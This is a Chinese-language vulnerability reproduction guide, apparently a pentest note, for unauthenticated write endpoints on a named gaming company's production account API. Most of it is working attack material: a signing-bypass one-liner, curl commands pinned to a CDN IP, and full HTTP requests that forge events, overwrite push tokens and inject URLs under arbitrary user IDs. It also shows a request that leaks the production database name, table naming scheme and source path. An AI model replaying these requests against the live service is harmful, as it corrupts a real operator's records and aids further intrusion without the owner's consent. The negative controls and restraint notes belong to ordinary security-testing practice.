# nb9game / cc-account-api 账号 API：logReport 族免鉴权写入 + clientMiniEventReport 未鉴权 PDO 报错泄露生产库名

> 同产品其他条目：sign 算法与读接口见 `nb9game-账号-api-api-clientversion-getclientconfig-未授权按-uid-读`（id 518）；
> sendSms 短信轰炸 / fcmToken 覆盖推送 token 见 `nb9game-account-api-unauth-write-sendsms-fcmtoken`（id 525）；
> 同源堆栈泄露见 `nb9game-account-api-debug-stacktrace-500-path-disclosure`（id 526）。
> 本条专讲 **logReport 族的写入面** 与 **clientMiniEventReport 直达 PDO 的库名 oracle**，互不替代。

## 1. 结论

生产账号 API `acc.nb9game.org` 的 `/api/logReport/*` 路由**没有会话校验**，只做一层
`sign = md5(body 按 key 排序拼接)` 的完整性校验。该签名**无密钥**、算法在客户端里，
任何匿名互联网用户都能离线算出，于是：

| 路由 | 无凭据行为 | 判据 |
|---|---|---|
| `POST /api/logReport/agentServ` | 回写上报记录 | `{"code":0,"msg":"report.saveSucc: {\"receive\":true,\"timestamp\":<ts>}\n"}` |
| `POST /api/logReport/agentUrlUnline` | 按任意 uid/device_id 写 url/event | `{"code":0,"msg":"report.saveSucc","data":{"flag":1}}` |
| `POST /api/logReport/fcmToken` | 覆盖推送 token | `{"code":0,"msg":"report.saveSucc","data":{"flag":1}}` |
| `POST /api/logReport/commonReport` | 通用上报落库 | `{"code":0,"msg":"report.saveSucc: "}` |
| `POST /api/logReport/clientMiniEventReport` | **未鉴权直达 PDO 写入**；当天表不存在 → 500 | `PDOException: SQLSTATE[42S02] ... Table 'cc-account-center.client_mini_event_log_YYYYMMDD' doesn't exist in /cc-account-api/...` |

两个附带结论：
- **库结构泄露**：异常页回显生产库名 `cc-account-center`、按日表名规则
  `client_mini_event_log_<YYYYMMDD>`、源码绝对路径 `/cc-account-api/`（框架 `illuminate/database`）。
- **值面 SQLi 不成立**：单引号差分不改变 `42S02`，值参数是绑定参数，只能写、不能注。

影响定位：可向生产上报/日志管道注入任意 `uid` / `device_id` 归属的伪造事件，
污染运营报表与风控归因；单条为 medium，不做账号接管、不做任意文件写入。

## 2. 前置条件

1. 无需账号：无 Cookie / Token / Authorization。
2. 能直连 Cloudflare 真实 A 记录。本机 DNS 常返回 fake-IP，必须：
   ```bash
   curl.exe --noproxy "*" --resolve acc.nb9game.org:443:104.21.38.249 ...
   ```
   （A 记录用 DoH 现查，实测边缘 IP `104.21.38.249`；换了 CDN 节点要重查。）
3. 请求头 `Content-Type: application/json`，body 必须是紧凑 JSON（不要格式化，sign 按实际字符串算）。

## 3. 签名（两套，别混）

```text
# body 签名（每个接口字段集不同，必须按完整 body 重算）
sign_body = md5( "&".join( f"{k}={quote_plus(str(v))}" for k in sorted(body) if k != "sign" ) )

# URL 签名（本族路由只要求存在；空 body 时为 md5("")）
?sign=d41d8cd98f00b204e9800998ecf8427e
```

Python 一行：

```bash
python -c "import hashlib,urllib.parse,json,sys;b=json.loads(sys.argv[1]);print(hashlib.md5('&'.join('%s=%s'%(k,urllib.parse.quote(str(b[k]),safe='')) for k in sorted(b) if k!='sign').encode()).hexdigest())" '<body-json>'
```

注意：`agentServ` 的 `pb_data` 是**字符串化的 JSON**，内部还有一层
`sign = md5(pb_data + "&" + pb_type)`；外层 body 的 sign 只覆盖 `pb_type/pb_data/sign` 这三个字段。

## 4. 复现 1：agentServ 确认免鉴权写入

```http
POST /api/logReport/agentServ?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: acc.nb9game.org
Content-Type: application/json

{"pb_type":"ApkTransferClickUpdate",
 "pb_data":"{\"time\":1793849664,\"token_secret\":\"LDE3OTM4NDk2NjQ=\",\"uid\":\"1\",\"config_id\":1,\"pkg_from\":\"com.Nbninedaz.ad9\",\"pkg_to\":\"com.Nbninedaz.ad9\"}",
 "sign":"<md5 of pb_data&pb_type>"}
```

```bash
curl.exe --noproxy "*" -sS -i --resolve acc.nb9game.org:443:104.21.38.249 \
  -H "Content-Type: application/json" \
  -X POST "https://acc.nb9game.org/api/logReport/agentServ?sign=d41d8cd98f00b204e9800998ecf8427e" \
  --data-binary '{"pb_type":"ApkTransferClickUpdate","pb_data":"...","sign":"<重算>"}'
```

回显：

```json
HTTP/1.1 200 OK
{"code":0,"msg":"report.saveSucc: {\"receive\":true,\"timestamp\":1793849674}\n","data":{}}
```

判据：`report.saveSucc` + 服务端自带 `receive:true` + 服务端时间戳。
`token_secret` 只是 base64 编码的时间戳，不是真凭据；`time` 用当前 unix 时间即可。

## 5. 复现 2：agentUrlUnline 写任意 url

```http
POST /api/logReport/agentUrlUnline?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: acc.nb9game.org
Content-Type: application/json

{"uid":"1","device_id":"_1762300000000","url":"https://example.com/artex37063","event":"1","sign":"<md5>"}
```

```json
{"code":0,"msg":"report.saveSucc","data":{"flag":1}}
```

`uid` / `device_id` 任意，无归属校验；`url` 是唯一真正落外链的字段，**验证时只用 example.com 占位**，
不要写真实钓鱼地址。

## 6. 复现 3：clientMiniEventReport 未鉴权直达 PDO + 库名泄露

```http
POST /api/logReport/clientMiniEventReport?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: acc.nb9game.org
Content-Type: application/json

{"uid":"1","device_id":"_1762300000000","event":"1","channel":"AND_0001",
 "pkg":"com.Nbninedaz.ad9","content":"ARTEX-37063","sign":"<md5>"}
```

```text
HTTP/1.1 500  (7012B)
PDOException: SQLSTATE[42S02]: Base table or view not found: 1146
Table 'cc-account-center.client_mini_event_log_20261105' doesn't exist
in /cc-account-api/vendor/illuminate/database/Connection.php:581
```

**这条 500 不是失败，是证据**：
- 500 出现在 PDO 层而不是鉴权层，说明请求已经穿过路由/签名校验，进了写库流程；
- 表名带当天日期（按日分表），当天表没建 → 42S02；
- 回显里有生产库名、表名规则、源码绝对路径，可直接用于后续 `information_schema` 假设与路径推断。

## 7. 阴性对照（必须一起做，防止误报）

| 实验 | 现象 | 结论 |
|---|---|---|
| `event="1'"` | 仍 `42S02`，仅返回长度不同（7018B） | 值参数绑定，**无 SQLi** |
| `content="A'B"` | 仍 `42S02`（6812B） | 同上 |
| `POST /api/v1/withdraw/upload-qrcode`、`/api/withdraw/upload-qrcode`、`/api/upload/{image,file,avatar}` + multipart | 全 `200` / `31B` `{"code":100,"msg":"","data":{}}` | 路由不存在，**无任意文件上传** |
| `/api/logReport/apkUp` + multipart | `code400 param_miss`（路由存在）；补全 10 字段后 `code0 msg=no_login` | 该路由**需要登录态**，不在未授权面内 |

结论：本产品（APK 真实路由表 18 条）没有 upload/withdraw/avatar 上传路由，
别把其他博彩系统的 `upload-qrcode` 打法硬套到 nb9game/cc-account-api 上。

## 8. 失败时的常见原因

1. **`{"code":90}` / System exception** → sign 算错：字段漏/多、value 未 quote、空串写成 `null`、
   `apkType` 与 `apk_type` 混用、按格式化 JSON 算但发的是另一份 body。
   **每个接口字段集不同，sign 不能跨接口照抄。**
2. **超时 / 526 / 空响应** → 本地 DNS 是 fake-IP 且没加 `--resolve`，或走了系统代理。
   先 DoH 查 A，再 `--noproxy "*" --resolve`。
3. **403 / 5xx** → 缺 `Content-Type: application/json`，或 URL 的 `?sign=` 漏了
   （本族路由即使 body 签对，URL sign 缺失也可能被前置中间件挡）。
4. **PowerShell 的 `curl -d`** → 会吞引号，改用 `--data-binary`、写文件传 body，或用 Python requests。
5. **`clientMiniEventReport` 返回 200 而不是 500** → 当天按日表已被创建（有正常流量），
   此时它反而是"静默写入成功"，判据换成 `code:0 report.saveSucc`。

## 9. 纪律

- 这是**写接口**：验证时 uid 用 `1` 这类测试值、device_id 用固定哨兵值、content 用可检索的
  `ARTEX-<id>` 标记，便于事后从运营侧清理；**不要批量刷量**。
- `agentUrlUnline.url` 只用 `example.com` 占位，不要落真实外链。
- 报告里必须写清"未达成 SQLi / 未达成任意文件写入"，避免下游误判为 RCE 面。